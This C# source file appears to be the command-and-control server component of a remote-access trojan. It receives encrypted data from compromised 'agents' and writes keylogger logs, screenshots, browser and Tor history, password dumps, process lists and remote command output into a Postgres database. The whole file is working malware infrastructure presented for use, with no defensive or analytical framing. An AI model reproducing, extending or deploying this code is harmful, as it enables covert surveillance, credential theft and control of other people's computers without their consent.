using Network;
using PostgresUsageClass;
using System.Text;
using UsingProtobuf;

using UsingProtobuf;
using System.Text;
using PostgresUsageClass;
using Network;
using System.ComponentModel.Design;

namespace HandleCommandProtoBufMSG
{
    public class HandleMessages
    {
        public static void StartReceiverThread(PostgresUsage postgres, Net net)
        {
            Thread receiveMessagesThread = new Thread(() => ProcessMessages(postgres, net));
            receiveMessagesThread.IsBackground = true;
            receiveMessagesThread.Start();
        }
        public static void ProcessMessages(PostgresUsage postgres, Net net)
        {
            while (true)
            {
                if (net != null)
                {
                    if (net.IsOnline())
                    {
                        try
                        {
                            string MSG = net.ReceiveDecryptedMessageToString();
                            if (MSG == "CLOSE_CONNECTION") {
                                Console.WriteLine("Received message: " + MSG);
                                break;
                            }
                            string[] split = MSG.Split(Protocol.Delimiters.Field);
                            Console.WriteLine("Type: " + split[0] + " Size: " + split[1] + " ID/ProtobufType: " + split[2]);
                            if (split[0] == Protocol.MessageTypes.Command)
                            {
                                Console.WriteLine("Received Command Output");

                                HandleCommand.HandleCommandOutput(postgres, net, int.Parse(split[1]), split[2]);
                            }
                            else if (split[0] == Protocol.MessageTypes.Protobuf)
                            {
                                Console.WriteLine("Received Protobuf");
                                HandleProtoBuf.HandleProtobufMessage(postgres, net, int.Parse(split[1]), split[2]);

                            }
                            else
                            {
                                Console.WriteLine("Unknown message type received: " + MSG);
                            }
                        }
                        catch (Exception ex)
                        {
                            Console.WriteLine("Theres an error in receving message: " + ex.ToString());
                        }
                    }
                    else
                    {
                        Console.WriteLine("Connection lost. Stopping message processing.");
                        break;
                    }
                }
                else {
                    break;
                }
            }
            Console.WriteLine("Message processing thread exiting.");
        }

        public class HandleProtoBuf
        {
            static int FindBytePattern(byte[] array, byte[] pattern)
            {
                for (int i = 0; i <= array.Length - pattern.Length; i++)
                {
                    bool match = true;
                    for (int j = 0; j < pattern.Length; j++)
                    {
                        if (array[i + j] != pattern[j])
                        {
                            match = false;
                            break;
                        }
                    }
                    if (match)
                        return i;
                }
                return -1;
            }
            public static void HandleProtobufMessage(PostgresUsage postgres, Net net, int size, string protobufType)
            {
                try
                {
                    Console.WriteLine($"Size: {size}");
                    byte[] endMarker = Encoding.UTF8.GetBytes("<-Brother|");
                    int totalDecrypted = 0;
                    List<byte> buffer = new List<byte>();
                    List<byte> decryptedOutput = new List<byte>();
                    // Process chunks
                    while (totalDecrypted < size)
                    {
                        byte[] data = net.ReceiveMessageToBytes(Protocol.Settings.NetworkSettings.MaxChunkSize);
                        if (data == null || data.Length == 0)
                            break;

                        buffer.AddRange(data);
                        while (true)
                        {

                            int endPos = FindBytePattern(buffer.ToArray(), endMarker);

                            if (endPos == -1)
                                break;

                            endPos += endMarker.Length;

                            // Extract chunk
                            byte[] completeChunk = buffer.Take(endPos).ToArray();
                            buffer.RemoveRange(0, endPos);

                            try
                            {
                                MessageFormating MF = new MessageFormating();
                                string chunkStr = Encoding.UTF8.GetString(completeChunk);
                                if (MF.CheckIfMessageIsValid(chunkStr))
                                {
                                    string readableChunk = MF.ConvertToReadableMessage(chunkStr);
                                    byte[] decryptedChunk = net.GetSymmetricKey().DecryptWithBase64((readableChunk));
                                    decryptedOutput.AddRange(decryptedChunk);
                                    totalDecrypted += decryptedChunk.Length;

                                    if (totalDecrypted % 1024000 < decryptedChunk.Length)
                                    {
                                        Console.WriteLine($"Decrypted chunk: {decryptedChunk.Length} bytes, total: {totalDecrypted}/{size}");
                                    }
                                }
                            }
                            catch (Exception ex)
                            {
                                Console.WriteLine($"Error decrypting chunk: {ex.Message}");
                                break;
                            }

                            if (totalDecrypted >= size)
                                break;
                        }

                        // Process all complete chunks in buffer


                        if (totalDecrypted >= size)
                            break;
                    }

                    byte[] outputb = decryptedOutput.ToArray();
                    Console.WriteLine($"Final decrypted size: {outputb.Length} bytes");

                    // Process based on type
                    ProcessProtoBufMessage(postgres, protobufType, outputb);
                }
                catch (Exception ex)
                {
                    Console.WriteLine($"ProtoBuf handler error: {ex.Message}");
                }
            }
            public static void ProcessProtoBufMessage(PostgresUsage postgres, string protobufType, byte[] data)
            {
                switch (protobufType)
                {
                    case "SimpleStringOutput":
                        UsingProtobuf.SimpleStringOutputt message = new UsingProtobuf.SimpleStringOutputt(data);
                        Console.WriteLine("Condition: " + message.GetCondition());
                        Console.WriteLine("Output: " + message.GetOutput());
                        AgentDatabaseUsage.InsertMessage(postgres, message.GetCondition(), message.GetOutput());
                        break;
                    case "ScreenShotOutput":
                        UsingProtobuf.ScreenShotOutputt screenShot = new ScreenShotOutputt(data);
                        Console.WriteLine("Condition: " + screenShot.GetConditon());
                        AgentDatabaseUsage.InsertScreenShot(postgres, screenShot.GetConditon(), screenShot.GetScreenshotFile());
                        break;
                    case "KeyLoggerOutput":
                        UsingProtobuf.KeyLoggerOutputt keyLogger = new KeyLoggerOutputt(data);
                        Console.WriteLine("Condition: " + keyLogger.GetConditon());
                        AgentDatabaseUsage.InsertKeyLogInterval(postgres, keyLogger.GetConditon(), keyLogger.GetLog());
                        break;
                    case "HistoryDumpOutput":
                        UsingProtobuf.HistoryDumpOutputt history = new HistoryDumpOutputt(data);
                        Thread t = new Thread(() => HistorySQLiteToPostgres(postgres, history.GetCondition(), history.GetBrowserName(), history.GetUserProfile(), history.GetHistoryFile()));
                        t.IsBackground = true;
                        t.Start();
                        break;
                    case "PasswordDumpOutput":
                        UsingProtobuf.PasswordDumpOutputt passwords = new PasswordDumpOutputt(data);
                        string[] passwordStrings = passwords.GetPasswordDumpString().Split('\n');
                        Thread ttt = new Thread(() => AgentDatabaseUsage.InsertPasswordDump(postgres, passwordStrings));
                        ttt.IsBackground = true;
                        ttt.Start();
                        break;
                    case "CurrentWorkingProcessess":
                        Console.WriteLine("Got CurrentWorkingProcessess");
                        UsingProtobuf.CurrentWorkingProcessess processess = new CurrentWorkingProcessess(data);
                        Thread tt = new Thread(() => AgentDatabaseUsage.InsertCurrentWorkingProcesses(postgres, processess.GetNameOfProcesses(), processess.GetWorkingSeconds()));
                        tt.IsBackground = true;
                        tt.Start();
                        break;
                    default:
                        Console.WriteLine("Unknown Protobuf type: " + protobufType);
                        break;
                }
            }
            private static string GenerateRandomString()
            {
                Random rand = new Random();
                string str = string.Empty;
                for (int i = 0; i < 20; i++)
                {

                    // Generating a random number.
                    int randValue = rand.Next(0, 26);

                    // Generating random character by converting
                    // the random number into character.
                    char letter = Convert.ToChar(randValue + 65);

                    // Appending the letter to string.
                    str = str + letter;
                }
                return str;
            }

            public static void HistorySQLiteToPostgres(PostgresUsage postgres, string condition, string browser, string profile, byte[] file)
            {
                string generatedRandomFileName = GenerateRandomString();
                string path = "HistoryDumpTempFiles\\" + generatedRandomFileName;
                List<(string, DateTime)> historyEntries = new List<(string, DateTime)>();

                try
                {
                    if (!Directory.Exists("HistoryDumpTempFiles"))
                    {
                        Directory.CreateDirectory("HistoryDumpTempFiles");
                    }
                    FileStream stream = File.Create(path);
                    stream.Write(file, 0, file.Length);
                    stream.Close();

                    string connectionString = $"Data Source={path};Version=3;Read Only=True;";

                    using (var sqliteConnection = new System.Data.SQLite.SQLiteConnection(connectionString))
                    {
                        sqliteConnection.Open();
                        string query = GetQueryForBrowser(browser);
                        using (var command = new System.Data.SQLite.SQLiteCommand(query, sqliteConnection))
                        {
                            using (var reader = command.ExecuteReader())
                            {
                                while (reader.Read())
                                {
                                    try
                                    {
                                        string url = reader.GetString(0);
                                        long visitTimestamp = reader.GetInt64(1);

                                        // Convert timestamp to DateTime
                                        DateTime visitTime = ConvertToDateTime(visitTimestamp, browser);

                                        historyEntries.Add((url, visitTime));
                                    }
                                    catch (Exception ex)
                                    {
                                        Console.WriteLine($"Error reading row: {ex.Message}");
                                    }
                                }
                            }
                        }
                        sqliteConnection.Close();
                    }
                }
                catch (Exception e)
                {
                    Console.WriteLine("There a problem in Managing HistoryDump output: " + e.ToString());
                }
                finally
                {
                    try
                    {
                        if (File.Exists(path))
                        {
                            File.Delete(path);
                            Console.WriteLine($"Temporary file deleted");
                        }
                    }
                    catch (Exception ex)
                    {
                        Console.WriteLine($"Could not delete temporary file: {ex.Message}");
                    }
                }
                AgentDatabaseUsage.InsertHistoryBatch(postgres, condition, browser, profile, historyEntries);
            }
            private static DateTime ConvertToDateTime(long timestamp, string browserName)
            {
                browserName = browserName.ToLower();
                if (browserName.Contains("firefox"))
                {
                    DateTime unixEpoch = new DateTime(1970, 1, 1, 0, 0, 0, DateTimeKind.Utc);
                    return unixEpoch.AddTicks(timestamp * 10); // Convert microseconds to ticks
                }


                DateTime defaultEpoch = new DateTime(1601, 1, 1, 0, 0, 0, DateTimeKind.Utc);
                return defaultEpoch.AddTicks(timestamp * 10);
            }
            private static string GetQueryForBrowser(string browserName)
            {
                browserName = browserName.ToLower();
                if (browserName.Contains("firefox") || browserName.Contains("tor"))
                {
                    // Firefox schema
                    return @"SELECT url, last_visit_date 
                        FROM moz_places 
                        WHERE last_visit_date IS NOT NULL 
                        ORDER BY last_visit_date DESC 
                        LIMIT 10000";
                }

                // Default to Chrome schema
                return @"SELECT url, last_visit_time 
                    FROM urls 
                    ORDER BY last_visit_time DESC 
                    LIMIT 10000";
            }
        }
        public class HandleCommand
        {
            public static void HandleCommandOutput(PostgresUsage postgres, Net net, int size, string id, int count = 3)
            {
                try
                {
                    Console.WriteLine($"Size: {size}");

                    int totalDecrypted = 0;
                    List<string> buffer = new List<string>();

                    // Process chunks
                    while (totalDecrypted < size)
                    {
                        string data = net.ReceiveDecryptedMessageToString(Protocol.Settings.NetworkSettings.MaxChunkSize);
                        if (data == null || data.Length == 0)
                            break;

                        buffer.AddRange(data);
                        totalDecrypted += data.Length;

                        if (totalDecrypted >= size)
                            break;
                    }
                    if (totalDecrypted != size)
                    {
                        if (count != 0)
                        {
                            Console.WriteLine("GOT INVALID MESSAGE");
                            net.SendEncryptedStringToServer(Protocol.FunctionalMessages.HandleInterrupt.Interrupts.MessageInvalid + Protocol.Delimiters.Interrupt + id);
                            HandleCommandOutput(postgres, net, size, id, count - 1);
                        }
                        else
                        {
                            return;
                        }
                    }
                    else
                    {

                        net.SendEncryptedStringToServer(Protocol.FunctionalMessages.HandleInterrupt.Interrupts.MessageValid + Protocol.Delimiters.Interrupt + id);
                        Console.WriteLine("Total Decrypted: " + totalDecrypted);
                        string[] outputb = buffer.ToArray();
                        string output = "";
                        Console.WriteLine($"Final decrypted size: {outputb.Length} bytes");
                        Console.WriteLine("The Output is:");
                        foreach (string outputString in outputb)
                        {
                            Console.Write(output);
                            output += outputString;
                        }
                        AgentDatabaseUsage.InsertCommandOutputToLog(postgres, int.Parse(id), output);
                    }
                }
                catch (Exception ex)
                {
                    Console.WriteLine($"ProtoBuf handler error: {ex.Message}");
                }
                // Placeholder for command output handling logic
                Console.WriteLine("Handling command output...");
            }
        }
    }
}
